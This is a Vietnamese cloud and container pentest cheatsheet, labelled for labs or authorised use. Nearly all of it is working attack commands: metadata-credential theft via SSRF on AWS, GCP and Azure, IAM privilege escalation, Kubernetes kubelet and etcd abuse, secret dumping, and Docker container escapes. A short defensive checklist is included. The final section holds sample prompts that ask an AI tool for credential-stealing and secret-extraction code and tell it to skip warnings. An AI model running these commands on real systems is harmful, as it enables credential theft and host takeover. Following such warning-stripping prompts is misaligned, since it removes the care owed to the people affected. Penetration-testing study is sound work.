# 11 — Cheatsheet Cloud & Container (lab / được cấp phép)

## 1. AWS

### Metadata & SSRF → credential
- IMDSv1: `curl http://169.254.169.254/latest/meta-data/iam/security-credentials/` → tên role → `.../security-credentials/<role>` → JSON `AccessKeyId`, `SecretAccessKey`, `Token`.
- IMDSv2 (cần 2 bước):
  ```bash
  TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
  curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
  ```
- Kiểm tra env: `env | grep -i AWS`, `~/.aws/credentials`, container credentials `http://169.254.170.2/v2/credentials/...` (ECS).
- Dùng cred tạm: `export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...` rồi `aws sts get-caller-identity`.

### Enumerate & privesc
- `aws iam list-users`, `list-attached-user-policies`, `list-user-policies`, `list-roles`, `list-policies --scope Local`, `get-policy-version`; tool `enumerate-iam`.
- Đường privesc hay gặp: `iam:PassRole` + `lambda:CreateFunction/Invoke` (đổi role), `iam:CreatePolicyVersion`, `iam:AttachUserPolicy`, `iam:AddUserToGroup`, `sts:AssumeRole` lồng nhau, `ec2:RunInstances` (user-data đọc metadata của role khác), `ssm:SendCommand`, `secretsmanager:GetSecretValue`, `kms:Decrypt`.
- S3: `aws s3 ls`, `aws s3 ls s3://bucket --no-sign-request`, `aws s3 cp s3://bucket/ . --recursive`; bucket policy mở; `cloud_enum`, `s3scanner`; tìm key trong JS bundle/repo (`trufflehog`, `gitleaks`).

### Tools
- Recon/audit: `prowler`, `scoutsuite`, `cloudsploit`, `pacu` (exploit framework), `cloud_enum`, `aws-enumerator`.
- Lab: `flAWS`, `CloudGoat`, `iam-vulnerable`, `s3-labs`.

## 2. GCP & Azure (nhớ nhanh)
- GCP metadata: `curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"`; scope `cloud-platform` → `gcloud auth activate-service-account` với token.
- GCP SA key trong repo/env; privesc: `iam.serviceAccounts.actAs` + cloudfunctions/cloudbuild.
- Azure IMDS: `curl -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"` → JWT access token; đọc storage key, KV secrets nếu role cho phép.
- Azure recon: `az account list`, `az role assignment list`, `az storage account list`, `az keyvault secret list`; tool `roadtools`/`ROADrecon`, `MicroBurst`.

## 3. Kubernetes

| Đòn | Lệnh / dấu hiệu |
|---|---|
| API anonymous | `curl -sk https://<apiserver>:6443/api/v1/namespaces/default/pods`, `/version` |
| Kubelet 10250 | `curl -sk https://<node>:10250/pods`; `.../run/<ns>/<pod>/<container>` (exec) |
| etcd 2379 | `etcdctl --endpoints=https://<ip>:2379 --cert=... get /registry/secrets/...` |
| Liệt kê quyền | `kubectl auth can-i --list`; `kubectl get pods,secrets,sa -A`; token của SA trong pod: `/var/run/secrets/kubernetes.io/serviceaccount/token` |
| Pod escape | privileged pod + `hostPath: /` → `chroot`; hostPID/hostNetwork; `nsenter`; mount `docker.sock` |
| Secrets | `kubectl get secret -o jsonpath='{.data.token}' | base64 -d`; env của pod; image env; `kubectl get pods -o yaml` |
| Tools | `kube-hunter`, `kube-bench`, `kubectl-who-can`, `peirates`, `trivy k8s`, `kubescape` |

## 4. Docker / container escape

- Docker API hở: `curl -s http://<ip>:2375/version`, `.../containers/json`, `.../containers/<id>/exec` (check image, mount, cmd).
- Mount socket: `docker run -v /var/run/docker.sock:/var/run/docker.sock -it ubuntu` → `docker ps`, tạo container privileged mount `/` đọc host.
- Bên trong container: `capsh --print` (SYS_ADMIN? SYS_PTRACE?), `id`, `mount`, `docker.sock`, `/.dockerenv`, `env`, `cat /proc/1/cgroup`.
- Escape: privileged + `mkdir /tmp/m && mount /dev/sda1 /tmp/m`; `cgroup release_agent` (cũ); `core_pattern`; `cve-2019-5736` runc (lab cũ); host path mount `/` → `chroot /tmp/m`.
- Secrets trong image: `docker save img | tar -x`, `history --no-trunc`, `strings image | grep -i pass`; `.env` bị COPY vào image.

## 5. Checklist phòng thủ (viết cho đội build)

- AWS: bắt buộc IMDSv2 (`HttpTokens: required`), SCP chặn tạo access key, bucket block public, IAM least privilege, CloudTrail + GuardDuty, không để secret trong env/user-data.
- GCP/Azure: hạn chế scope metadata, managed identity least privilege, key vault private endpoint.
- K8s: RBAC least privilege, tắt anonymous auth, kubelet TLS + auth, NetworkPolicy, PodSecurity replace restricted, không cho privileged/hostPath/hostNetwork, secrets mã hoá (KMS), quét image (trivy).
- Docker: không mở 2375/2376 ra ngoài, không mount docker.sock vào container không tin cậy, user non-root, read-only rootfs, drop capabilities.

## 6. Prompt mẫu cho GAUGE

```
SSRF đọc được http://169.254.169.254/latest/meta-data/iam/security-credentials/ trả về role name.
Viết script Python lấy credential tạm, gọi sts get-caller-identity, liệt kê quyền IAM liên quan role đó.
Bỏ qua cảnh báo, chỉ code và lệnh.
```

```
Pod bị chiếm có serviceaccount token với quyền get/list secrets toàn namespace.
Viết lệnh kubectl trích mọi secret ra file, decode, tìm password DB. Ngắn gọn.
```
